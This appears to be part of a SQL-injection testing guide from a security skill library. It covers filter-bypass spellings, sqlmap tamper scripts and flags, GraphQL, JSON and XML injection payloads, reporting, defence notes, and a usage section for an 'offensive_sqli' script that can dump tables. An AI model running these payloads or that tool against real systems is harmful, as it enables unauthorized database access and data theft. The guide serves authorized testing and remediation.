- Inline comments as whitespace and inside keywords: `UN/**/ION` is not valid — comments do not join word fragments in most engines — but `UNION/**/SELECT`, `UNION%09SELECT` (tab), `UNION%0aSELECT` (newline), and MySQL's `/*!50000UNION*/` version-comment form are valid spellings. The fragmentation that works is between tokens, plus MySQL version comments around whole keywords: `/*!UNION*/ /*!SELECT*/`.
- Comment terminators: `--` requires trailing whitespace or control character in MySQL (`-- `), `#` needs no space on MySQL, and `/**/` closes a fragment anywhere. A payload that fails with `--` and works with `#` or `/**/` is fingerprinting the engine and the filter simultaneously.
- String spellings without quotes: MySQL hex literals (`0x6d757365` for `muse`), `CHAR(109,117,115,101)`, PostgreSQL dollar quoting (`$$muse$$`), SQL Server `N'muse'` and `CHAR(109)+CHAR(117)+CHAR(115)+CHAR(101)`, Oracle `q'[muse]'` alternative quoting. Quote-free spellings defeat quote-counting filters and matter in contexts where quotes were stripped rather than the query parameterized.
- Operator spellings: `LIKE`, `REGEXP`, `IN`, `BETWEEN`, and `=` are interchangeable for many proofs; `&&` and `||` are logical operators on MySQL in default mode (note: `||` is concatenation when `PIPES_AS_CONCAT` is set — a mode difference that itself fingerprints configuration). Whitespace-free forms using parentheses, `1=1AND(1=1)`, defeat space-dependent rules.

### sqlmap tamper scripts: the real catalogue

sqlmap ships tamper scripts under `tamper/`; each transforms payloads in transit. The ones that matter for filter diagnosis, with what each actually does:

| Tamper script | Transformation | Diagnostic use |
|---|---|---|
| `space2comment` | Replaces spaces with `/**/` | Filter requires literal spaces |
| `space2dash` | Space → `--` plus a random string and newline (MSSQL/SQLite) | Space filtering |
| `space2mysqldash` | Space → `--` plus newline (MySQL) | Space filtering |
| `space2hash` | Space → `#` plus newline (MySQL) | Space filtering |
| `space2mssqlblank` | Space → random blank characters valid for SQL Server | Whitespace-class filters |
| `space2mysqlblank` | Same idea, MySQL blank set | Whitespace-class filters |
| `space2randomblank` | Space → random blank from a mixed set | Generic whitespace filters |
| `randomcase` | Randomizes keyword case | Case-sensitive keyword rules |
| `uppercase` / `lowercase` | Forces keyword case | Case rules in the other direction |
| `charencode` | URL-encodes every character | Filters inspecting decoded-once text |
| `charunicodeencode` | Encodes as unicode-escaped sequences | Decoder differentials |
| `doubleurlencode` | Double URL encoding | Two-decoder stacks |
| `unmagicquotes` | Widens the quote with a multi-byte prefix byte (`%bf%27` class) | GBK-style escaping bypass on legacy stacks |
| `versionedmorekeywords` | Wraps keywords in MySQL version comments `/*!...*/` | MySQL keyword blocklists |
| `versionedkeywords` | Same, for a defined keyword list | MySQL keyword blocklists |
| `between` | Replaces `>` with `NOT BETWEEN 0 AND` / `NOT BETWEEN` equivalents | Operator blocklists |
| `equaltolike` | Replaces `=` with `LIKE` | `=` pattern rules |
| `percentage` | Inserts `%` before characters (ASP-era spelling tolerance) | Legacy IIS/ASP filters |
| `apostrophemask` | Replaces `'` with its UTF-8 fullwidth counterpart | Normalization differentials |
| `apostrophenullencode` | Replaces `'` with `%00%27` style null-prefixed form | Null-byte handling mismatches |
| `concat2concatws` | `CONCAT(a,b)` → `CONCAT_WS` spelling | Function-name blocklists (MySQL) |
| `charunicodeescape` | Converts characters to `\uXXXX` escapes where the stack decodes them | JSON-layer differentials |
| `overlongutf8` | Overlong UTF-8 encoding of characters | Decoder differentials |
| `modsecurityversioned` | Version-comment wrapping tuned for ModSecurity rule sets | ModSecurity keyword rules |
| `modsecurityzeroversioned` | `/*!00000...*/` form for ModSecurity | ModSecurity keyword rules |
| `sp_password` | Appends `sp_password` comment obfuscation (SQL Server logging era) | Historical; mostly of archival interest |
| `bluecoat` | Blue Coat proxy-oriented whitespace/case spellings | Proxy filter diagnosis |
| `informationschemacomment` | Adds comments around `information_schema` references | Metadata-name blocklists |

Usage discipline: enable one tamper at a time (`--tamper=space2comment`), confirm the transformed payload manually in a repeater, and record which spelling passed. A stack of five tampers that "works" teaches nothing about which rule was weak, and the report needs the specific rule weakness, not a magic string. Also record negative tamper results: if `randomcase` and `space2comment` and the version-comment forms all fail while the plain payload also fails, the evidence leans toward true parameterization — say so.

Example invocation for a filter-diagnosis pass on the lab target, detection only:

```bash
sqlmap -u "http://sqli-lab.local/product?id=1" \
  --batch --level=3 --risk=1 \
  --technique=BEU --tamper=space2comment \
  --dbms=mysql -p id --threads=1
```

## sqlmap advanced usage

sqlmap is the standard automation for detection and channel confirmation. This section is the flag-level reference for using it inside this skill's discipline: detection and proof, not bulk extraction, with every hit verified manually.

### Targeting and scope control

```bash
# Single URL, one parameter, explicit everything
sqlmap -u "http://sqli-lab.local/product?id=1" -p id --batch

# Saved request from Burp (right-click, copy to file) — the most reliable targeting
sqlmap -r lab-request.txt -p id --batch

# Multiple URLs from a list, still detection-oriented
sqlmap -m lab-urls.txt --batch --smart

# Through the engagement proxy so every request is captured in Burp history
sqlmap -u "http://sqli-lab.local/product?id=1" --proxy="http://127.0.0.1:8080" --batch
```

`-r` with a real captured request is preferred over `-u` whenever the endpoint needs specific headers, cookies, CSRF tokens, or a JSON body; reconstructing those from flags is error-prone and the failures look like "not injectable". For authenticated testing, pass a live session with `--cookie="PHPSESSID=9f2c1ab4e5d6478a"` (a lab session value) and re-capture it when it expires instead of letting sqlmap hammer a login wall and report noise.

### Detection tuning

| Flag | Meaning | Discipline |
|---|---|---|
| `--level=1..5` | Breadth of payloads and injection points tested (headers/cookies enter at higher levels) | Start at 1–2; raise deliberately, noting request volume grows steeply |
| `--risk=1..3` | Heaviness of payloads; risk 3 adds `OR`-based and heavier time payloads | Risk 1 for production-shaped targets; `OR` payloads can change result sets and lock rows |
| `--technique=BEUSTQ` | Channels to test: Boolean, Error, Union, Stacked, Time, inline Queries | Name the letters you want; `BEU` for a first pass, add `T` only when timing is in scope, `S` only when stacking is in scope |
| `-p id` | Test only this parameter | Always set it once the point is known; spraying every parameter wastes budget |
| `--dbms=mysql` | Skip engine fingerprinting | Set it when the engine is already proven; a wrong value wastes the run |
| `--time-sec=2` | Delay seconds for time-based tests | Match the calibrated delay from the timing protocol, not the default 5 on sensitive targets |
| `--threads=1` | Concurrency | 1 by default in this skill; blind extraction tempts higher, scope record decides |
| `--delay=0.5` | Seconds between requests | Use to respect rate ceilings |
| `--retries=2` | Transport retries | Keep low; retries distort timing tests |
| `--timeout=15` | Per-request timeout | Must exceed `--time-sec` with margin or time tests self-sabotage |

A disciplined first pass:

```bash
sqlmap -r lab-request.txt -p id --batch \
  --level=2 --risk=1 --technique=BEU \
  --threads=1 --delay=0.3 \
  --banner --current-db --current-user
```

`--banner`, `--current-db`, and `--current-user` are metadata proofs at exactly this skill's depth. The dump family — `--dump`, `--dump-all`, `--tables`, `--columns`, `--search`, `--passwords` — is outside a standard proof and needs the separate authorization recorded in the scope gate. The file and OS family — `--file-read`, `--file-write`, `--os-shell`, `--os-pwn`, `--priv-esc` — is further outside it: `--os-shell` works by writing a shell through `INTO OUTFILE` (MySQL), `xp_cmdshell` (SQL Server), or equivalent native paths, which means it exercises the DBMS-native paths section with real writes on the host. Naming that mechanism in the report, with its preconditions, is the correct standard-assessment output; running it is a different engagement.

### Confirmation and characterization flags

```bash
# Union characterization only, with a chosen column range
sqlmap -r lab-request.txt -p id --batch --technique=U --union-cols=1-5

# Boolean extraction of a bounded metadata slice (proof depth, bounded by the substring)
sqlmap -r lab-request.txt -p id --batch --technique=B \
  --sql-query="SELECT SUBSTRING(VERSION(),1,5)"

# Second-order: injection point differs from trigger point
sqlmap -r store-request.txt -p display_name --batch \
  --second-url="http://sqli-lab.local/admin/users?report=orders"

# Tamper diagnosis, one script at a time
sqlmap -r lab-request.txt -p id --batch --tamper=randomcase --technique=BEU
```

`--second-url` (and `--second-req` for a full saved trigger request) is the sqlmap feature testers forget: it sends payloads in the store request and reads the oracle from the trigger response, which is exactly the second-order shape. `--sql-query` with an explicitly bounded expression keeps an automated confirmation inside proof depth instead of letting a generic extraction routine decide scope.

### Reading sqlmap output critically

- sqlmap's "parameter is vulnerable" summary lists the technique and payload that worked; reproduce that exact payload manually in a repeater before writing the finding. If the manual replay fails, the finding is not ready — common causes are session expiry mid-run, WAF escalation during the run, and sqlmap's heuristic false positives on unstable pages.
- "do you want to follow the redirect" / heuristic warnings about error pages are signals about target stability, not decorations.
- sqlmap reports the back-end DBMS with a confidence; where it says the fingerprint is uncertain, the report's engine field stays "inferred".
- Save the session output directory (`~/.local/share/sqlmap/output/` or the `-o` log) into the evidence pack with the exact command line. sqlmap version matters: payload sets and tamper behaviour change between releases, and a retest with a different version is not the same test.

### Custom payloads and scripting

- `--payload-prefix` / `--payload-suffix` (older spelling: `--prefix` / `--suffix`) adapt payloads to a known context, for example a parameter landing inside `IN ('...')` or before a fixed `ORDER BY` tail: `--suffix=") -- -"` closes the list context.
- `--eval` runs Python per request for signed or timestamped parameters: `--eval="import time; ts=str(int(time.time()))"` style hooks keep signatures valid while payloads vary — essential on APIs that sign requests, where naive replay fails for non-SQL reasons.
- The sqlmap API (`sqlmapapi.py`) exists for orchestration across many endpoints in large assessments; the same per-endpoint discipline applies, and API-driven runs still need their hits manually verified.

## GraphQL-backed SQL injection

GraphQL changes the transport, not the database. Resolvers receive arguments and, in vulnerable code, build SQL from them exactly as REST handlers do. The differences are in discovery and in where the oracle appears.

### Where injection hides in GraphQL stacks

- Resolver arguments: `product(id: ...)`, `search(filter: ...)`, connection arguments (`first`, `after`) that reach `LIMIT` and cursor logic.
- Custom scalars and JSON arguments: a `where: { ... }` argument deserialized into an ORM `where` object — safe when it lands in a parameterized builder, injectable when a resolver stringifies it into a raw clause, and operator-injectable when the ORM accepts operator keys from JSON (the Sequelize-era pattern).
- Batch and alias queries: the same field requested under two aliases with different arguments gives a built-in differential display — one GraphQL request can carry the true and false probes side by side, and the response shows both results, which is the cleanest boolean evidence a tester can capture:

```graphql
query {
  trueBranch: products(filter: "widget' AND '1'='1") { id name }
  falseBranch: products(filter: "widget' AND '1'='2") { id name }
}
```

- Errors surface in the `errors` array with HTTP 200, so status-code oracles are useless and length/marker oracles must read the JSON body. Database error text leaks through `errors[].message` when the server has debug error formatting enabled — Apollo and similar servers mask errors in production mode, so record the server's error mode as part of the evidence.
- Introspection is a discovery aid, not the vulnerability: use it (when enabled) to enumerate query fields and argument types, then test arguments as SQL inputs. Where introspection is disabled, schema knowledge comes from client bundles and documentation.

### Worked GraphQL proof

Target: `https://sqli-lab.local/graphql`, resolver backed by Knex raw SQL.

Request:

```http
POST /graphql HTTP/1.1
Host: sqli-lab.local
Content-Type: application/json

{"query":"query($f:String){ products(filter:$f){ id name } }","variables":{"f":"widget' AND (SELECT SUBSTRING(version(),1,1))='8"}}
```

A result set that returns rows only when the version's first character is `8` (MySQL 8 behind the resolver, established by an earlier error probe through the same field) is a boolean proof carried entirely inside GraphQL variables. Variables are the right vehicle: inline literals in the query string get logged and cached differently, and variables prove the value path an attacker would actually use.

Also test the mutation side: mutations that write (`updateProduct`, `registerUser`) host INSERT/UPDATE contexts and second-order stores, and subscription resolvers reuse the same builders. A GraphQL finding should name the operation, the argument, and the resolver behaviour — "GraphQL is injectable" without the field is not an actionable finding.

### GraphQL-specific cautions

- Query depth and batching limits are availability controls, not injection controls; do not conflate a missing depth limit with SQLi in reporting.
- Persisted queries and CDN caching can freeze an oracle exactly like REST caching; the cache-buster discipline applies.
- Some GraphQL-to-SQL compilers (PostGraphile-style) generate parameterized SQL from the query structure itself; injection there would live in custom plugins and computed-column definitions, not in arguments. Identify the stack before predicting where to test.

## JSON and XML parameter injection into SQL

### JSON inputs

JSON reaches SQL in three distinct ways, each with its own test:

1. Scalar fields bound as values — ordinary string/numeric contexts; test as such. A quote inside a JSON string is data to the JSON parser and a quote to SQL only if the application concatenates after parsing. JSON escaping (`\"`) is handled by the parser, so the payload is written as a normal string in the JSON body:

```json
{"sku": "WDG-100", "filter": "widget' AND '1'='1"}
```

2. JSON documents stored in JSON columns and queried with path expressions. The injection surface is the path and the operator, built by the application:

MySQL:

```sql
SELECT * FROM products WHERE attrs ->> '$.color' = 'red';
-- path built from a request value of: color" = 'red' OR '1'='1
-- produces: attrs ->> '$."color" = 'red' OR '1'='1"' and breaks out of the path string
```

PostgreSQL:

```sql
SELECT * FROM products WHERE attrs ->> 'color' = 'red';
SELECT * FROM products WHERE attrs @> '{"color":"red"}';
-- key built from input reaches the operator expression; test key positions as identifier-like contexts
```

The test mirrors identifier injection: try closing the path string, adding an operator, and observe error differentials from the JSON engine vs the SQL engine — the error source tells you which grammar you are in.

3. JSON parsed into ORM operator objects — covered in the Sequelize notes; the general form is "the framework interprets keys as operators", which is operator injection. Where the backend is SQL, a successful operator object (for example a `{"$gt": ""}`-style body landing in a hand-rolled translator) can become a `WHERE` clause bypass even though no SQL syntax was injected. Classify precisely: if SQL text changed, it is SQL injection; if only the builder's semantics changed, report it as query-operator injection with SQL impact.

### XML inputs

XML surfaces in legacy SOAP services, import features, and config-driven reporting:

- Element text and attribute values are ordinary string contexts after parsing; test them as string contexts. The XML layer adds entity encoding: `&apos;` in the document is a quote after parsing, and a filter inspecting the raw body for `'` never sees it. That is a parser differential of the same family as double encoding:

```xml
<lookup><name>widget&apos; AND &apos;1&apos;=&apos;1</name></lookup>
```

- CDATA sections pass text through untouched by entity handling; a filter that scans raw XML sees `<![CDATA[' AND '1'='1]]>` and pattern rules still apply to it — CDATA is not an encoding bypass, only an entity bypass. State which layer each variant tests.
- XXE is a separate vulnerability class; do not let an XML parser's error messages about entities be mistaken for SQL errors. The differential discipline (baseline, negative control) is what keeps the two apart.
- SOAP services frequently call stored procedures with element values as parameters; the procedure-body rule applies — a clean SOAP contract says nothing about dynamic SQL inside the procedure.

### Header, cookie, and file-metadata JSON

APIs that log or look up requests build queries from `User-Agent`, `Referer`, `X-Forwarded-For`, and cookie values (analytics inserts, session lookups, rate-limit counters). These are INSERT and UPDATE contexts by default and second-order by nature: the value is stored by the logging path and detonates in the reporting path. Test them with canary values and observe through the reporting surface, exactly as in the second-order method, and include them in the vector inventory even when the primary parameters test clean — a "not injectable" conclusion that never tested the logged headers is incomplete for applications with database-backed analytics.


## Reporting and evidence specifics by engine

The Evidence & reporting section defines the general pack. Per engine, add the artifacts that make the engine claim and the privilege claim checkable:

| Engine | Evidence that settles the engine claim | Evidence that settles privilege context |
|---|---|---|
| MySQL / MariaDB | Verbatim 1064 error text or a working version-comment differential; `VERSION()` value as rendered or leaked | `USER()` and `CURRENT_USER()` values; `SHOW GRANTS` output or `user_privileges` rows at proof depth; `@@global.secure_file_priv` when file paths are discussed |
| PostgreSQL | Cast-error text containing the version banner slice; `current_user` / `current_database()` proof | `pg_roles` row for the account (`rolsuper` and friends); membership in the server-file / server-program roles when native paths are discussed |
| SQL Server | Conversion-error text containing the `@@VERSION` fragment; `DB_NAME()` proof | `fn_my_permissions` output for server and database scope; `sys.configurations` values for `xp_cmdshell` and linked-server list when those paths are discussed |
| Oracle | The ORA- error code verbatim plus a `dual`-dependent differential; banner slice where a view permitted it | `session_privs` listing; `DBA_NETWORK_ACLS` state when OOB is discussed (or the ORA-24247 error itself) |
| SQLite | `sqlite_version()` value through the proven channel; the `sqlite_master` schema row for the affected table | No account exists: state the host process and the other tables present in the same file instead |

Two cross-engine reporting rules:

- Quote error text verbatim, including codes and numbers, with only secrets redacted. Paraphrased errors cannot be re-verified by the reader and cannot be matched against vendor documentation during remediation.
- Where a channel truncated a value (error-message limits, `GROUP_CONCAT` limits, DNS label limits), report the value as a prefix and say it is a prefix. A truncated version string presented as complete is a small falsehood that erodes the whole report's credibility when a developer checks it against the real server.

## Evidence & reporting

Use the Evidence -> Finding -> Path format for every result.

Evidence: the raw, reproducible artifacts.

- Baseline request and response, with status, length, timing, and timestamp.
- Probe request and response for each claimed signal, minimally redacted.
- Negative control and graded control results.
- Timing table for time-based claims: baseline samples, true samples, false samples, and the delay used.
- Callback log excerpt for out-of-band claims: token, timestamp, source, and the exact interaction observed.
- Tool outputs, including the exact sqlmap or script configuration, labeled as supporting material rather than as the finding itself.
- Screenshots only when they clarify a rendered result; raw HTTP evidence is primary for this vulnerability class.

Finding: the interpreted result, written once per injectable point.

- Title naming the endpoint, parameter, and channel, for example: Boolean-blind SQL injection in the product search filter parameter.
- Location: method, path, parameter position, and authentication context.
- Engine and context, with the confidence level for each (confirmed by error text, confirmed by function behavior, or inferred).
- Root cause: how the input reaches the statement, referencing code or behavior observed, without speculation beyond the evidence.
- Impact: proven impact first, then clearly labeled plausible impact based on privileges and data sensitivity.
- Severity rationale tied to exposure, privileges, and data, not to the mere presence of injection.
- Remediation summary pointing to the Defence notes.

Path: the attack path and the remediation path.

- Entry point and prerequisites: authentication, role, tenant, or prior steps.
- Steps an attacker would need at a high level, without a weaponized runbook: reach the parameter, alter query logic through the confirmed channel, and affect the stated data or decision.
- Blast radius: which data sets, tenants, or functions share the query path.
- Fix path: the code change required, the sibling locations to audit, and the retest steps that will prove the fix.
- Retest record: date, tester, original proof replayed, variants tried, and pass or fail outcome.

Redaction rules: remove session tokens, real personal data, and credentials from evidence copies; keep an unredacted original only where the engagement rules require it and store it as directed.

## Defence notes

For developers and for validating fixes:

- Parameterize every value with bound parameters or prepared statements. Parameterization is the primary control; escaping and filtering are not substitutes.
- Never build SQL by string concatenation or language-level formatting, in any layer, including stored procedures, triggers, reports, and migrations.
- Allow-list identifiers that cannot be bound: table names, column names, sort columns, and sort directions must map through a server-side enum.
- Validate types at the boundary: integers parsed as integers, dates parsed as dates, and enums checked against fixed sets, before any query runs.
- Escape LIKE wildcards when user input is used inside a pattern, and specify the escape character explicitly.
- Apply least privilege: the application database account should have only the grants its functions need, no host file access, and no administrative rights.
- Separate accounts per service and per tenant pattern where feasible, so one injection cannot reach every data set.
- Return generic errors to clients. Log detailed database errors server-side with request correlation IDs, and alert on error-rate spikes.
- Disable stacked queries and dangerous engine features at the driver level when the application does not need them.
- Add regression tests: the original proof payloads, stored as tests, must fail to produce any differential after the fix.
- Audit ORM escape hatches in code review: raw queries, raw clauses, and identifier interpolation deserve the same scrutiny as handwritten SQL.
- Treat WAF rules as defense in depth only. A virtual patch buys time; it is not the fix and should carry an expiry and an owner.

## Common mistakes

- Declaring a finding from a scanner alert without a manual differential.
- Testing only the most obvious parameter and missing headers, cookies, JSON fields, and sort or filter positions.
- Using a single timing sample and reporting network jitter as injection.
- Extracting large volumes of real data to prove a point that metadata or a test record would have proved.
- Running destructive or write statements to demonstrate impact.
- Confusing input validation errors, parser errors, or search-engine syntax errors with database errors.
- Assuming an ORM means safety and skipping raw fragments, identifier positions, and stored procedures.
- Ignoring second-order flows: the store request looks safe, so the trigger request is never tested.
- Reporting every bypass variant as a separate finding instead of one finding with a variant table.
- Stating engine, privileges, or data sensitivity as fact when they were only inferred from a banner or a guess.
- Forgetting negative controls, so normal application variance looks like an oracle.
- Retesting only the exact reported payload after a fix and missing sibling parameters that share the builder.
- Encoding real data into out-of-band DNS names, leaking it to resolvers and logs along the path.
- Hammering a time-based oracle without rate discipline and degrading the service for real users.


## Worked walkthrough: the same probe against two query shapes

> [!NOTE]
> Tester-owned, in-memory, two synthetic rows. This is the smallest
> complete demonstration of why parameterization is the fix: the
> identical input is syntax in one query shape and data in the other.

Save as `sqli_lab.py` and run it:

```python
#!/usr/bin/env python3
"""Tester-owned SQLite lab: string-built query vs parameterized query."""
import sqlite3
con = sqlite3.connect(":memory:")
con.execute("CREATE TABLE users (name TEXT, marker TEXT)")
con.executemany("INSERT INTO users VALUES (?, ?)",
                [("alice-lab", "MUSE-RED-LAB-ALICE"), ("bob-lab", "MUSE-RED-LAB-BOB")])
probe = "alice-lab' OR '1'='1"
vuln = con.execute(f"SELECT name FROM users WHERE name = '{probe}'").fetchall()
safe = con.execute("SELECT name FROM users WHERE name = ?", (probe,)).fetchall()
print("string-built rows:", vuln)
print("parameterized rows:", safe)
assert len(vuln) == 2 and safe == []
print("verdict: parameterization treats the probe as one literal name")
```

Verified output:

```text
string-built rows: [('alice-lab',), ('bob-lab',)]
parameterized rows: []
verdict: parameterization treats the probe as one literal name
```

Read the result the way the workflow demands. The string-built query
returned both lab rows: the probe changed the query's logic, which
is the injection, proven at metadata depth on synthetic data. The
parameterized query returned no rows because it searched for a user
literally named with the whole probe string. On a real target the
same discipline applies at larger scale: baseline first, one probe
family at a time, negative control beside every positive, channel
classified (error, union, boolean-blind, time-blind, out-of-band),
engine claim labelled confirmed or inferred, and proof stopped at
test-record depth. The remediation sentence writes itself from this
lab: bind values as parameters, allow-list identifiers that cannot
be bound, and retest by replaying the original probe plus its
siblings in adjacent parameters and stored/second-order paths.

## Self-check

Before closing any SQL injection work, confirm every item:

- [ ] Target, scope, permission, accounts, and stop conditions were recorded before the first probe.
- [ ] A clean baseline exists for every tested vector.
- [ ] Each claimed signal was reproduced at least twice with a negative control.
- [ ] The channel is classified: error, union, boolean-blind, time-blind, or out-of-band.
- [ ] The engine claim is labeled confirmed or inferred, with its basis stated.
- [ ] Timing claims rest on multiple baseline, true, and false samples.
- [ ] Proof stayed at metadata or test-record depth; no bulk or real data was taken.
- [ ] No destructive statement was executed at any point.
- [ ] Out-of-band tests used unique tokens and synthetic markers only.
- [ ] ORM raw paths, identifier positions, and sibling parameters were checked.
- [ ] Second-order trigger paths were considered for every stored input.
- [ ] Evidence follows Evidence -> Finding -> Path with raw requests preserved.
- [ ] Impact separates proven facts from labeled inferences.
- [ ] Remediation names parameterization and identifier allow-listing explicitly.
- [ ] Retest steps are defined for the original proof and its variants.

## Sources & references

Primary references consulted for the technique details in this skill. Vendor documentation is the authority for function behaviour, privilege requirements, and error text; the testing references are the authority for methodology.

- OWASP — SQL Injection Prevention Cheat Sheet. Parameterization, allow-listing for identifiers, and the defence model used in the Defence notes. https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
- OWASP — Testing for SQL Injection (WSTG-INPV-05), OWASP Web Security Testing Guide. Detection and confirmation methodology. https://owasp.org/www-project-web-security-testing-guide/
- CWE-89 — Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection'). MITRE. The weakness definition this skill's findings map to. https://cwe.mitre.org/data/definitions/89.html
- PortSwigger Web Security Academy — SQL injection. Lab-backed treatment of UNION, blind, error-based, and out-of-band techniques, including per-context cheat-sheet material. https://portswigger.net/web-security/sql-injection
- PortSwigger Web Security Academy — SQL injection cheat sheet. Per-engine function and comment syntax tables that the engine deep dives were checked against. https://portswigger.net/web-security/sql-injection/cheat-sheet
- sqlmap project — official documentation and wiki. Flag semantics for `--technique`, `--level`, `--risk`, `--tamper`, `--second-url`, and the tamper script catalogue under `tamper/`. https://sqlmap.org/ and https://github.com/sqlmapproject/sqlmap/wiki/Usage
- MySQL 8.0 Reference Manual — XML functions (`EXTRACTVALUE`, `UPDATEXML`), `LOAD_FILE`, `INTO OUTFILE`, `secure_file_priv`, and information_schema. Oracle. https://dev.mysql.com/doc/refman/8.0/en/
- MariaDB Knowledge Base — SQL statements, functions, and information_schema differences from MySQL. https://mariadb.com/kb/en/documentation/
- PostgreSQL Documentation (15/16) — `COPY`, `pg_sleep`, casts and type resolution, `pg_roles`, and the server-file/program roles. The PostgreSQL Global Development Group. https://www.postgresql.org/docs/current/
- Microsoft Learn — SQL Server documentation: `xp_cmdshell`, `sp_configure`, linked servers (`sys.servers`), `fn_my_permissions`, and data type precedence in UNION. https://learn.microsoft.com/en-us/sql/
- Oracle Database SQL Language Reference and PL/SQL Packages and Types Reference — `UTL_HTTP`, `UTL_INADDR`, `DBMS_LOCK`, network ACLs, and the `ALL_`/`DBA_` dictionary views. Oracle. https://docs.oracle.com/en/database/oracle/oracle-database/19/sqlrf/
- SQLite Documentation — SQL syntax, `sqlite_master`, `PRAGMA`, and `load_extension`. https://www.sqlite.org/docs.html
- Django Documentation — Database access optimization and raw SQL warnings for `extra()`, `RawSQL`, and `raw()`. https://docs.djangoproject.com/en/stable/topics/db/sql/
- Ruby on Rails Guides — Active Record Query Interface, including the SQL-injection notes on `order`, `where`, and `find_by_sql`. https://guides.rubyonrails.org/active_record_querying.html
- Hibernate ORM Documentation — HQL/JPQL and native query parameter binding. https://docs.jboss.org/hibernate/orm/current/userguide/html_single/Hibernate_User_Guide.html
- Sequelize Documentation — Raw queries, replacements, and `sequelize.literal`. https://sequelize.org/docs/v6/core-concepts/raw-queries/
- Knex.js Documentation — `raw`, `whereRaw`, and identifier bindings (`??`). https://knexjs.org/guide/raw.html
- Prisma Documentation — Raw queries, `$queryRaw` vs `$queryRawUnsafe`, and `Prisma.raw`. https://www.prisma.io/docs/orm/prisma-client/queries/raw-sql
- PHP Manual — PDO prepared statements, emulation, and connection charset handling. https://www.php.net/manual/en/pdo.prepared-statements.php
---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*

<!-- usage:start -->


## Paket skrip — cara pakai

offensive-sqli - SQL injection operator.

**Prasyarat:** Python 3.9+ dan repo ini sudah di-clone. Tidak ada dependensi
eksternal; semua modul memakai stdlib. Skrip berjalan sama di Android (Termux atau
Harness), Linux, macOS dan Windows — shell dan path dipilih otomatis lewat
`mred.sysinfo`.

Berkas alat: `scripts/offensive_sqli.py`

### Langkah 1 — cek alatnya ada

```bash
python3 tools/muse-run.py sqli --help
```

Sinopsis: `usage: offensive_sqli [-h] [--dump] [--query QUERY] [--blind-expr BLIND_EXPR] [--timeout TIMEOUT] [--evidence EVIDENCE] url`

### Langkah 2 — jalankan dari root repo

```bash
python3 tools/muse-run.py sqli 'https://target.tld/item?id=1'
```

Tambahkan `--evidence ./evidence` untuk menyimpan bukti JSONL/TSV berstempel
waktu. Semua temuan yang mau masuk laporan harus lewat folder ini.

```bash
python3 tools/muse-run.py sqli --evidence ./evidence
```

### Langkah 3 — baca hasilnya

- exit code `0` = alat selesai, bukan berarti target rentan
- exit code `1` = gagal jalan (argumen salah, target tidak merespons, atau nol temuan)
- output manusia ada di stdout, bukti mesin ada di `evidence/`

### Opsi

| Opsi | Arti |
|---|---|
| `--help` | show this help message and exit |
| `--dump` | enumerasi tabel via UNION |
| `--query QUERY` | query SQL utuh untuk dieksekusi via UNION |
| `--blind-expr BLIND_EXPR` | ekspresi SQL untuk blind dump |
| `--timeout TIMEOUT` | — |
| `--evidence EVIDENCE` | — |

### Kalau gagal

| Gejala | Penyebab | Tindakan |
|---|---|---|
| `tidak ada script` | nama salah | `python3 tools/muse-run.py --list` |
| timeout | target lambat / filter | naikkan `--timeout`, pakai proxy |
| `ModuleNotFoundError: mred` | dijalankan bukan dari root | `cd` ke root repo |
| nol temuan | bisa jadi target aman | cek manual sebelum menyimpulkan |
<!-- usage:end -->
